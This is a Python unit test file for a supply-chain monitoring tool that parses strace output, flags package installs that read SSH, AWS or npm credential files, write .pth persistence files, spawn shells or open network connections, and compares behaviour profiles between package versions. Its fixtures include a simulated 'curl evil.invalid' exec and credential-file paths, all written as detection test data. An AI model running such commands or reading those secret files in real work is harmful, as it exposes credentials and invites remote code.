import tempfile
import unittest

from bguard.events import Event, collect, dns_name, normalize, parse_line
from bguard.profile import Profile, load, save, without_version


def hexed(text):
    return '"' + "".join(f"\\x{byte:02x}" for byte in text.encode()) + '"'


def opened(path, flags="O_RDONLY", result="3", folder="/work"):
    return f"openat(AT_FDCWD<{folder}>, {hexed(path)}, {flags}) = {result}"


class ParseLine(unittest.TestCase):
    def test_reading_a_key_is_a_secret(self):
        line = opened("/home/dev/.ssh/id_ed25519")
        self.assertEqual(parse_line(line), [Event("secret", "/home/dev/.ssh/id_ed25519")])

    def test_looking_for_a_missing_key_still_counts(self):
        line = opened("/home/dev/.aws/config", result="-1 ENOENT (No such file or directory)")
        self.assertEqual(parse_line(line)[0].kind, "secret")

    def test_dot_dot_cannot_hide_a_path(self):
        line = opened("../home/dev/x/../.npmrc")
        self.assertEqual(parse_line(line), [Event("secret", "/home/dev/.npmrc")])

    def test_pth_file_is_persistence(self):
        line = opened("/work/venv/lib/site-packages/a.pth", "O_WRONLY|O_CREAT")
        self.assertEqual(parse_line(line)[0].kind, "persist")

    def test_library_reads_are_ignored(self):
        self.assertEqual(parse_line(opened("/usr/lib/libc.so.6")), [])

    def test_exec_keeps_its_arguments(self):
        line = f"execve({hexed('/bin/sh')}, [{hexed('sh')}, {hexed('-c')}], 0x7ff /* 9 vars */) = 0"
        self.assertEqual(parse_line(line), [Event("exec", "sh -c")])

    def test_connect_to_an_address(self):
        line = ("connect(3<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(443), "
                f"sin_addr=inet_addr({hexed('203.0.113.9')})}}, 16) = -1 ENETUNREACH (x)")
        self.assertEqual(parse_line(line), [Event("network", "connect 203.0.113.9:443")])

    def test_dns_question(self):
        packet = b"\0" * 12 + b"\x07example\x03com\0\0\x01\0\x01"
        self.assertEqual(dns_name(packet), "example.com")
        self.assertIsNone(dns_name(b"\0" * 12 + b"\x3fshort"))


class Collect(unittest.TestCase):
    def test_our_own_command_is_left_out(self):
        def run(*argv):
            return f"execve({hexed(argv[0])}, [{', '.join(map(hexed, argv))}], 0x1 /* 1 vars */) = 0"

        ours = run("npm", "rebuild") + "\n" + run("node", "/bin/npm", "rebuild")
        found = collect({"install": [[ours, run("curl", "evil.invalid")]]})
        self.assertEqual(found, {Event("exec", "curl evil.invalid"): ["install"]})

    def test_a_work_write_matters_after_install(self):
        line = opened("/work/node_modules/other/index.js", "O_WRONLY|O_CREAT")
        self.assertEqual(collect({"install": [[line]]}), {})
        self.assertEqual(len(collect({"import": [[line]]})), 1)


class Normalize(unittest.TestCase):
    def test_only_random_names_are_folded(self):
        self.assertEqual(normalize("/tmp/tmpab12_cd9/x"), "/tmp/tmp*/x")
        self.assertEqual(normalize("/tmp/xrandom07/random01.py"), "/tmp/xrandom*/random*.py")
        self.assertEqual(normalize("/tmp/payload"), "/tmp/payload")


class Profiles(unittest.TestCase):
    key = Event("secret", "/home/dev/.npmrc")

    def test_behavior_seen_only_sometimes_is_still_reported(self):
        old, new = Profile("npm", "a@1", 3), Profile("npm", "a@2", 3)
        for found in ({}, {self.key: ["import"]}, {}):
            new.add_run(found)
        self.assertEqual(new.new_since(old)[self.key].runs, 1)

    def test_one_sighting_in_the_old_version_makes_it_normal(self):
        old, new = Profile("npm", "a@1", 2), Profile("npm", "a@2", 1)
        old.add_run({self.key: ["import"]})
        old.add_run({})
        new.add_run({self.key: ["import"]})
        self.assertEqual(new.new_since(old), {})

    def test_names_that_change_every_run_are_folded(self):
        profile = Profile("npm", "a@1", 2)
        for name in ("ab12cd34", "xy98zw76"):
            profile.add_run({Event("write", f"/tmp/{name}"): ["import"],
                             Event("write", "/tmp/payload1"): ["import"]})
        profile.fold_random()
        self.assertEqual({event.detail for event in profile.events},
                         {"/tmp/payload1", "/tmp/<8 random letters>"})

    def test_random_folder_in_the_middle_is_folded(self):
        profile = Profile("npm", "a@1", 2)
        for name in ("LqtUMU", "QozrdS"):
            profile.add_run({Event("write", f"/home/dev/.cache/tmp-{name}/a.zip"): ["install"]})
        profile.fold_random()
        self.assertEqual({event.detail for event in profile.events},
                         {"/home/dev/.cache/tmp-<6 random letters>/a.zip"})

    def test_the_package_version_is_not_behavior(self):
        found = {Event("exec", "tool --service=1.2.3 --old=11.2.3"): ["use"]}
        self.assertEqual(without_version(found, "tool@1.2.3"),
                         {Event("exec", "tool --service=<version> --old=11.2.3"): ["use"]})
        self.assertEqual(without_version(found, "examples/tool"), found)

    def test_save_and_load_keep_everything(self):
        profile = Profile("npm", "a@1", 1, problems=["x"])
        profile.add_run({self.key: ["import"]})
        with tempfile.TemporaryDirectory() as tmp:
            save(profile, f"{tmp}/a.json")
            self.assertEqual(load(f"{tmp}/a.json"), profile)


if __name__ == "__main__":
    unittest.main()
